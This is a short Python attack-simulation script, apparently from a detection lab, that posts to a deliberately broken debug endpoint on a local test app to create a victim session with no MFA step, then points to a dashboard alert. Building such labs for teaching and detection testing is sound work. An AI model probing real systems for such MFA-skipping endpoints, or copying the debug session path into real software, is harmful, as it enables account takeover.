"""
Attack Simulation: Missing MFA Challenge (Broken Endpoint)
--------------------------------------------------------------
Simulates an attacker discovering a forgotten/misconfigured "debug" or
legacy endpoint that creates a fully authenticated session without
ANY MFA challenge at all. This mirrors real-world MFA bypass
vulnerabilities where a secondary code path skips the MFA enforcement
that the main login flow has.

Run the target app first (python app/server.py), then run this:
    python attacks/missing_mfa_attack.py
"""

import requests
from config import TARGET_URL, VICTIM_USER

ATTACKER_IP = "203.0.113.201"


def run():
    print(f"[*] Attacker discovers an internal/debug endpoint that creates "
          f"a session for '{VICTIM_USER}' with no MFA step at all...\n")

    r = requests.post(f"{TARGET_URL}/debug/create-session", json={
        "username": VICTIM_USER,
        "sim_ip": ATTACKER_IP,
        "device_id": "unknown-exploit-device",
    })
    print(f"  -> {r.json()}")
    print("\n[+] Attack complete. Check the dashboard for a MISSING_MFA_CHALLENGE alert.")


if __name__ == "__main__":
    run()
